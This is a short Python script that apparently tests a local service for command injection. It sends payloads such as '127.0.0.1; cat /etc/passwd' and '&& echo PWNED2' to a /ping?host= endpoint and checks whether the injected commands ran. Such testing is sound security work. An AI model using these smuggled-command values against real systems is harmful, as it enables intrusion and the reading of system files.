import json
import sys
import urllib.parse
import urllib.request

sys.stdout.reconfigure(encoding="utf-8")
BASE = "http://127.0.0.1:8766"


def get(p, t=10):
    try:
        r = urllib.request.urlopen(BASE + p, timeout=t)
        return r.status, r.read().decode("utf-8", "replace")
    except Exception as e:
        return -1, str(e)[:70]


print("health:", get("/health"))
print("\n== 命令注入（Linux /bin/sh）")
for payload in ["127.0.0.1",
                "127.0.0.1; echo PWNED",
                "127.0.0.1 && echo PWNED2",
                "127.0.0.1 | echo PWNED3",
                "127.0.0.1; cat /etc/passwd"]:
    q = urllib.parse.quote(payload, safe="")
    c, b = get("/ping?host=" + q, 15)
    hit = "PWNED" in b or "root:" in b
    print(f"  {payload!r:34} rc={c:3} hit={hit}  {b.strip()[:50]!r}")

print("\nstats:", get("/stats")[1])
